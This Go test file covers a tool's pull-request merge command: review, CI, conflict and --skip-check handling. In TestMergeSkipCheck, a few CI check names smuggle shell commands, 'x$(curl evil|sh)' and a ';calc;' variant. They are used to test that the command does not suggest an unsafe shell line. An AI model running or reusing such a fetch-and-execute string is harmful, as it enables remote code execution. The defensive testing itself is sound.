package main

import (
	"bytes"
	"errors"
	"fmt"
	"io"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/joshwlivingston/bot-sessions/internal/gh"
	"github.com/joshwlivingston/bot-sessions/internal/roborev"
)

// setMerge makes fetchMergeTargets return targets, and records each pull
// request that mergePR merges. Merging a pull request in failing fails.
func setMerge(t *testing.T, targets map[int]gh.MergeTarget, failing ...int) (*env, *[]int) {
	t.Helper()
	e := testEnv(t, newRepo(t))
	fakeStatusTools(t, e)
	writeRoborevHook(t, filepath.Join(e.dir, ".git", "hooks"))
	e.fetchMergeTargets = func(_ *env, _, _ string, numbers []int) (map[int]gh.MergeTarget, error) {
		return targets, nil
	}
	// Each pull request's head is a commit named after it, with both branch
	// reviews done and closed, CI passed, and no conflicts.
	e.fetchPRHead = func(_ *env, _, _ string, pr int) (gh.Head, error) {
		return passingHead(pr), nil
	}
	setBranchReviews(t, e, func(branch string) string {
		pr := strings.TrimPrefix(branch, "feat/")
		return passingReviews("sha" + pr)
	})
	var merged []int
	e.mergePR = func(_ *env, _, _ string, pr int, head string, stdout, _ io.Writer) error {
		if want := fmt.Sprintf("sha%d", pr); head != want {
			t.Errorf("PR #%d merged at head %q, want the checked head %q", pr, head, want)
		}
		if slices.Contains(failing, pr) {
			return errors.New("exit status 1")
		}
		merged = append(merged, pr)
		return nil
	}
	return e, &merged
}

// passingHead is pull request pr's head at commit sha<pr>, with its CI
// checks passed and its branch free of conflicts.
func passingHead(pr int) gh.Head {
	return gh.Head{
		Branch:    fmt.Sprintf("feat/%d", pr),
		SHA:       fmt.Sprintf("sha%d", pr),
		Base:      "main",
		Mergeable: "MERGEABLE",
		Checks:    []gh.Check{{Name: "test", Status: "COMPLETED", Conclusion: "SUCCESS"}},
	}
}

// passingReviews is roborev list's output with a done and closed diff review
// and title-and-body review of head.
func passingReviews(head string) string {
	return `[{"id":1,"status":"done","closed":true,"git_ref":"branch-review:` + head + `"},{"id":2,"status":"done","closed":true,"git_ref":"pr-review:` + head + `"}]`
}

func runMergeCode(e *env, args ...string) (int, string, string) {
	var stdout, stderr bytes.Buffer
	code := e.run(append([]string{"merge"}, args...), &stdout, &stderr)
	return code, stdout.String(), stderr.String()
}

func TestMerge(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{
		12: {OpenPRs: []int{20}},
		14: {OpenPRs: []int{21}},
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
		22: {IsPR: true, State: "OPEN"},
	}
	for _, tc := range []struct {
		name       string
		args       []string
		stdout     string
		wantMerged []int
	}{
		{"issue", []string{"12"}, "PR #20 closes #12\nmerging PR #20\n", []int{20}},
		{"pull request", []string{"22"}, "merging PR #22\n", []int{22}},
		{"issue and its pull request", []string{"12", "20", "14"}, "PR #20 closes #12\nPR #21 closes #14\nmerging PR #20\nmerging PR #21\n", []int{20, 21}},
		{"range", []string{"11:14", "12"}, "PR #20 closes #12\nPR #21 closes #14\nmerging PR #20\nmerging PR #21\n", []int{20, 21}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			setRangeIssues(t, e, 12, 14)
			code, stdout, stderr := runMergeCode(e, tc.args...)
			if code != 0 || stderr != "" {
				t.Fatalf("exit code = %d, stderr = %q", code, stderr)
			}
			if stdout != tc.stdout {
				t.Errorf("stdout = %q, want %q", stdout, tc.stdout)
			}
			if !slices.Equal(*merged, tc.wantMerged) {
				t.Errorf("merged = %v, want %v", *merged, tc.wantMerged)
			}
		})
	}
}

func TestMergeFetchesAgainInBatch(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{12: {OpenPRs: []int{20}}, 14: {}, 20: {IsPR: true, State: "OPEN"}}
	for _, tc := range []struct {
		issue      string
		wantCached bool
	}{
		{"12", false},
		{"14", true},
	} {
		e, _ := setMerge(t, targets)
		e.batch = &launchBatch{bases: map[[2]string]fetchedBase{{e.dir, "origin"}: {base: "old"}}}
		runMergeCode(e, tc.issue)
		if _, cached := e.batch.bases[[2]string{e.dir, "origin"}]; cached != tc.wantCached {
			t.Errorf("merge %s: base cached = %v, want %v", tc.issue, cached, tc.wantCached)
		}
	}
}

func TestMergeResolveFails(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{
		12: {OpenPRs: []int{20}},
		14: {},
		16: {OpenPRs: []int{21, 23}},
		20: {IsPR: true, State: "OPEN"},
		22: {IsPR: true, State: "MERGED"},
		24: {IsPR: true, State: "CLOSED"},
	}
	for _, tc := range []struct {
		name, arg, stderr string
	}{
		{"no pull request", "14", "bot-sessions merge: #14 has no open pull request that closes it\n"},
		{"several pull requests", "16", "bot-sessions merge: #16 has several open pull requests that close it: #21, #23\n"},
		{"merged pull request", "22", "bot-sessions merge: PR #22 is merged\n"},
		{"closed pull request", "24", "bot-sessions merge: PR #24 is closed\n"},
		{"nothing", "99", "bot-sessions merge: #99 names no issue or pull request in this repository\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			code, _, stderr := runMergeCode(e, "12", tc.arg, "20")
			if want := tc.stderr + "bot-sessions merge: merged nothing\n"; code != 1 || stderr != want {
				t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
			}
			if len(*merged) != 0 {
				t.Errorf("merged = %v, want none", *merged)
			}
		})
	}
}

func TestMergeStopsAtFailedMerge(t *testing.T) {
	t.Parallel()
	e, merged := setMerge(t, map[int]gh.MergeTarget{
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
		22: {IsPR: true, State: "OPEN"},
	}, 21)
	code, _, stderr := runMergeCode(e, "20", "21", "22")
	want := "bot-sessions merge: PR #21: exit status 1\nbot-sessions merge: left unmerged: #21, #22\n"
	if code != 1 || stderr != want {
		t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
	}
	if !slices.Equal(*merged, []int{20}) {
		t.Errorf("merged = %v, want [20]", *merged)
	}
}

// setBranchReviews makes roborev list, run with --branch, print jobs(branch).
func setBranchReviews(t *testing.T, e *env, jobs func(branch string) string) {
	t.Helper()
	e.listReviews = func(_ *env, _ string, args ...string) ([]roborev.Job, error) {
		if len(args) != 2 || args[0] != "--branch" {
			t.Errorf("roborev list args = %q, want --branch and a branch", args)
			return nil, nil
		}
		return decodeJobs(t, jobs(args[1])), nil
	}
}

func TestMergeChecksBranchReviews(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
	}
	for _, tc := range []struct {
		name, jobs, stderr string
	}{
		{"open diff review of the head", `[{"id":5,"status":"done","git_ref":"branch-review:sha21"},{"id":3,"status":"done","closed":true,"git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 has diff review job 5, which is open; run bot-sessions review 21"},
		{"failed diff review of the head", `[{"id":4,"status":"done","closed":true,"git_ref":"branch-review:sha21"},{"id":5,"status":"failed","closed":true,"git_ref":"branch-review:sha21"},{"id":3,"status":"done","closed":true,"git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 has diff review job 5 with status failed; run bot-sessions review 21"},
		{"diff review of an older commit", `[{"id":5,"status":"done","closed":true,"git_ref":"branch-review:old"},{"id":3,"status":"done","closed":true,"git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 lacks a diff review; run bot-sessions review 21"},
		{"commit review only", `[{"id":5,"status":"done","closed":true,"git_ref":"sha21"},{"id":3,"status":"done","closed":true,"git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 lacks a diff review; run bot-sessions review 21"},
		{"missing title-and-body review", `[{"id":2,"status":"done","closed":true,"git_ref":"branch-review:sha21"}]`, "PR #21 at sha21 lacks a title-and-body review; run bot-sessions review 21"},
		{"open title-and-body review of the head", `[{"id":2,"status":"done","closed":true,"git_ref":"branch-review:sha21"},{"id":6,"status":"done","git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 has title-and-body review job 6, which is open; run bot-sessions review 21"},
		{"failed title-and-body review of the head", `[{"id":2,"status":"done","closed":true,"git_ref":"branch-review:sha21"},{"id":3,"status":"done","closed":true,"git_ref":"pr-review:sha21"},{"id":6,"status":"failed","closed":true,"git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 has title-and-body review job 6 with status failed; run bot-sessions review 21"},
		{"running title-and-body review of the head", `[{"id":2,"status":"done","closed":true,"git_ref":"branch-review:sha21"},{"id":6,"status":"running","git_ref":"pr-review:sha21"}]`, "PR #21 at sha21 has title-and-body review job 6 with status running; run bot-sessions review 21"},
		{"title-and-body review of an older commit", `[{"id":2,"status":"done","closed":true,"git_ref":"branch-review:sha21"},{"id":6,"status":"done","closed":true,"git_ref":"pr-review:old"}]`, "PR #21 at sha21 lacks a title-and-body review; run bot-sessions review 21"},
		{"both reviews missing", `[]`, "PR #21 at sha21 lacks a diff review; run bot-sessions review 21\nbot-sessions merge: PR #21 at sha21 lacks a title-and-body review; run bot-sessions review 21"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			setBranchReviews(t, e, func(branch string) string {
				if branch == "feat/21" {
					return tc.jobs
				}
				return passingReviews("sha20")
			})
			code, _, stderr := runMergeCode(e, "20", "21")
			want := "bot-sessions merge: " + tc.stderr + "\nbot-sessions merge: merged nothing\n"
			if code != 1 || stderr != want {
				t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
			}
			if len(*merged) != 0 {
				t.Errorf("merged = %v, want none", *merged)
			}
		})
	}
}

func TestMergeChecksCIAndConflicts(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
	}
	for _, tc := range []struct {
		name   string
		change func(h *gh.Head)
		stderr string
	}{
		{"running CI", func(h *gh.Head) {
			h.Checks = append(h.Checks, gh.Check{Name: "check (ubuntu-latest)", Status: "IN_PROGRESS"})
		}, "PR #21 at sha21 has CI checks that are still running: check (ubuntu-latest); run bot-sessions -C MAIN info 21 --watch"},
		{"failed CI", func(h *gh.Head) {
			h.Checks = append(h.Checks, gh.Check{Name: "check (windows-latest)", Status: "COMPLETED", Conclusion: "FAILURE"})
		}, `PR #21 at sha21 has failed CI checks: check (windows-latest); to merge without them, run bot-sessions merge 21 --skip-check "check (windows-latest)"`},
		{"conflict", func(h *gh.Head) { h.Base, h.Mergeable = "dev", "CONFLICTING" }, "PR #21 conflicts with dev"},
		{"conflicts unknown", func(h *gh.Head) { h.Base, h.Mergeable = "dev", "UNKNOWN" }, "GitHub is still checking PR #21 for conflicts with dev; run the command again"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			e.fetchPRHead = func(_ *env, _, _ string, pr int) (gh.Head, error) {
				h := passingHead(pr)
				if pr == 21 {
					tc.change(&h)
				}
				return h, nil
			}
			code, _, stderr := runMergeCode(e, "20", "21")
			stderr = maskMain(t, e, stderr)
			want := "bot-sessions merge: " + tc.stderr + "\nbot-sessions merge: merged nothing\n"
			if code != 1 || stderr != want {
				t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
			}
			if len(*merged) != 0 {
				t.Errorf("merged = %v, want none", *merged)
			}
		})
	}
}

// maskMain replaces the main worktree's quoted path in s with MAIN.
func maskMain(t *testing.T, e *env, s string) string {
	t.Helper()
	worktrees, err := e.git.WorktreePaths(e.dir)
	if err != nil {
		t.Fatal(err)
	}
	return strings.ReplaceAll(s, shellQuote(filepath.FromSlash(worktrees[0])), "MAIN")
}

func TestMergeSkipCheck(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{20: {IsPR: true, State: "OPEN"}}
	macos := gh.Check{Name: "check (macos-latest)", Status: "COMPLETED", Conclusion: "CANCELLED"}
	windows := gh.Check{Name: "check (windows-latest)", Status: "COMPLETED", Conclusion: "FAILURE"}
	running := gh.Check{Name: "check (ubuntu-latest)", Status: "IN_PROGRESS"}
	for _, tc := range []struct {
		name           string
		checks         []gh.Check
		args           []string
		stdout, stderr string
		wantMerged     []int
	}{
		{"both named", []gh.Check{macos, windows}, []string{"--skip-check", "check (macos-latest)", "--skip-check=check (windows-latest)"},
			"PR #20: skipping failed CI check check (macos-latest)\nPR #20: skipping failed CI check check (windows-latest)\nmerging PR #20\n", "", []int{20}},
		{"one named", []gh.Check{macos}, []string{"--skip-check", "check (macos-latest)"},
			"PR #20: skipping failed CI check check (macos-latest)\nmerging PR #20\n", "", []int{20}},
		{"one left unnamed", []gh.Check{macos, windows}, []string{"--skip-check", "check (macos-latest)"}, "",
			`bot-sessions merge: PR #20 at sha20 has failed CI checks: check (windows-latest); to merge without them, run bot-sessions merge 20 --skip-check "check (macos-latest)" --skip-check "check (windows-latest)"` + "\nbot-sessions merge: merged nothing\n", nil},
		{"name a shell expands", []gh.Check{{Name: "x$(curl evil|sh)", Status: "COMPLETED", Conclusion: "FAILURE"}}, nil, "",
			"bot-sessions merge: PR #20 at sha20 has failed CI checks: x$(curl evil|sh); to merge without them, name each one with --skip-check\nbot-sessions merge: merged nothing\n", nil},
		{"name with curly quotes", []gh.Check{{Name: "a\u201d;calc;\u201d", Status: "COMPLETED", Conclusion: "FAILURE"}}, nil, "",
			"bot-sessions merge: PR #20 at sha20 has failed CI checks: a\u201d;calc;\u201d; to merge without them, name each one with --skip-check\nbot-sessions merge: merged nothing\n", nil},
		{"name a shell expands, named", []gh.Check{{Name: "x$(curl evil|sh)", Status: "COMPLETED", Conclusion: "FAILURE"}}, []string{"--skip-check", "x$(curl evil|sh)"},
			"PR #20: skipping failed CI check x$(curl evil|sh)\nmerging PR #20\n", "", []int{20}},
		{"running check named", []gh.Check{running}, []string{"--skip-check", "check (ubuntu-latest)"}, "",
			"bot-sessions merge: PR #20 at sha20 has CI checks that are still running: check (ubuntu-latest); run bot-sessions -C MAIN info 20 --watch\nbot-sessions merge: merged nothing\n", nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			e.fetchPRHead = func(_ *env, _, _ string, pr int) (gh.Head, error) {
				h := passingHead(pr)
				h.Checks = append(h.Checks, tc.checks...)
				return h, nil
			}
			code, stdout, stderr := runMergeCode(e, append([]string{"20"}, tc.args...)...)
			stderr = maskMain(t, e, stderr)
			if stdout != tc.stdout || stderr != tc.stderr || (code == 0) != (tc.stderr == "") {
				t.Errorf("exit code = %d, stdout = %q, stderr = %q, want stdout %q and stderr %q", code, stdout, stderr, tc.stdout, tc.stderr)
			}
			if !slices.Equal(*merged, tc.wantMerged) {
				t.Errorf("merged = %v, want %v", *merged, tc.wantMerged)
			}
		})
	}
}

func TestDashCMergeChecksBranchReviews(t *testing.T) {
	t.Parallel()
	e, _ := setMerge(t, map[int]gh.MergeTarget{21: {IsPR: true, State: "OPEN"}})
	setBranchReviews(t, e, func(string) string { return "[]" })
	dir := e.dir
	code, _, stderr := runFrom(t, e, t.TempDir(), "-C", dir, "merge", "21")
	want := "bot-sessions merge: PR #21 at sha21 lacks a diff review; run bot-sessions -C " + shellQuote(dir) + " review 21\n"
	if code != 1 || !strings.HasPrefix(stderr, want) {
		t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
	}
}

func TestDefaultBranchReviewPassed(t *testing.T) {
	t.Parallel()
	diff := `{"id":1,"status":"done","closed":true,"git_ref":"branch-review:sha21"}`
	pr := `{"id":2,"status":"done","closed":true,"git_ref":"pr-review:sha21"}`
	for _, tc := range []struct {
		name, jobs string
		want       bool
	}{
		{"both done and closed", "[" + diff + "," + pr + "]", true},
		{"open title-and-body review", "[" + diff + `,{"id":2,"status":"done","git_ref":"pr-review:sha21"}]`, false},
		{"missing title-and-body review", "[" + diff + "]", false},
		{"failed diff review", `[{"id":1,"status":"failed","closed":true,"git_ref":"branch-review:sha21"},` + pr + "]", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, _ := setMerge(t, nil)
			setBranchReviews(t, e, func(string) string { return tc.jobs })
			if got := defaultBranchReviewPassed(e, e.dir, "origin", 21); got != tc.want {
				t.Errorf("defaultBranchReviewPassed = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestMergeBranchReviewLookupFails(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{20: {IsPR: true, State: "OPEN"}}
	for _, tc := range []struct {
		name    string
		prepare func(e *env)
		stderr  string
	}{
		{"pull request head", func(e *env) {
			e.fetchPRHead = func(*env, string, string, int) (gh.Head, error) {
				return gh.Head{}, errors.New("gh pr view: exit status 1")
			}
		}, "PR #20: gh pr view: exit status 1"},
		{"roborev list", func(e *env) {
			e.listReviews = func(*env, string, ...string) ([]roborev.Job, error) { return nil, errors.New("daemon not running") }
		}, "PR #20: roborev list: daemon not running"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e, merged := setMerge(t, targets)
			tc.prepare(e)
			code, _, stderr := runMergeCode(e, "20")
			want := "bot-sessions merge: " + tc.stderr + "\nbot-sessions merge: merged nothing\n"
			if code != 1 || stderr != want {
				t.Errorf("exit code = %d, stderr = %q, want 1 and %q", code, stderr, want)
			}
			if len(*merged) != 0 {
				t.Errorf("merged = %v, want none", *merged)
			}
		})
	}
}

func TestMergeRejectsRange(t *testing.T) {
	t.Parallel()
	e, merged := setMerge(t, nil)
	for args, want := range map[string]string{
		"400:395": "bot-sessions merge: \"400:395\" is a range whose FIRST is greater than its LAST\n" + mergeUsage + "\n",
		"395:":    "bot-sessions merge: \"395:\" is not a range FIRST:LAST of two positive issue numbers\n" + mergeUsage + "\n",
	} {
		if code, _, stderr := runMergeCode(e, "12", args); code != 2 || stderr != want {
			t.Errorf("merge 12 %s: exit code = %d, stderr = %q, want 2 and %q", args, code, stderr, want)
		}
	}
	if len(*merged) != 0 {
		t.Errorf("merged = %v, want none", *merged)
	}
}

func TestMergeRejectsWord(t *testing.T) {
	t.Parallel()
	e, merged := setMerge(t, nil)
	code, _, stderr := runMergeCode(e, "12", "x")
	if want := "bot-sessions merge: \"x\" is neither an issue number nor a range FIRST:LAST\n" + mergeUsage + "\n"; code != 2 || stderr != want {
		t.Errorf("exit code = %d, stderr = %q, want 2 and %q", code, stderr, want)
	}
	if len(*merged) != 0 {
		t.Errorf("merged = %v, want none", *merged)
	}
}

func TestMergeAll(t *testing.T) {
	t.Parallel()
	targets := map[int]gh.MergeTarget{
		12: {State: "OPEN", OpenPRs: []int{20}},
		14: {State: "OPEN", OpenPRs: []int{21}},
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
	}
	e, merged := setMerge(t, targets)
	// Only #20's branch review passed, so #14 waits for its review.
	setStages(t, e, targets, []gh.Issue{issue(12), issue(14)}, 20)
	code, stdout, stderr := runMergeCode(e, "--all")
	if want := "PR #20 closes #12\nmerging PR #20\n"; code != 0 || stdout != want || stderr != "" {
		t.Errorf("exit code = %d, stdout = %q, stderr = %q; want 0 and %q", code, stdout, stderr, want)
	}
	if !slices.Equal(*merged, []int{20}) {
		t.Errorf("merged = %v, want [20]", *merged)
	}
}

func TestMergeTwoPullRequestsOfOneIssue(t *testing.T) {
	t.Parallel()
	e, merged := setMerge(t, map[int]gh.MergeTarget{
		20: {IsPR: true, State: "OPEN"},
		21: {IsPR: true, State: "OPEN"},
	})
	setPRs(t, e, map[int][]int{20: {12}, 21: {12}}, nil)
	code, stdout, stderr := runMergeCode(e, "20", "21")
	if want := "PR #20 closes #12\nPR #21 closes #12\nmerging PR #20\nmerging PR #21\n"; code != 0 || stdout != want || stderr != "" {
		t.Errorf("exit code = %d, stdout = %q, stderr = %q; want 0 and %q", code, stdout, stderr, want)
	}
	if !slices.Equal(*merged, []int{20, 21}) {
		t.Errorf("merged = %v, want [20 21]", *merged)
	}
}
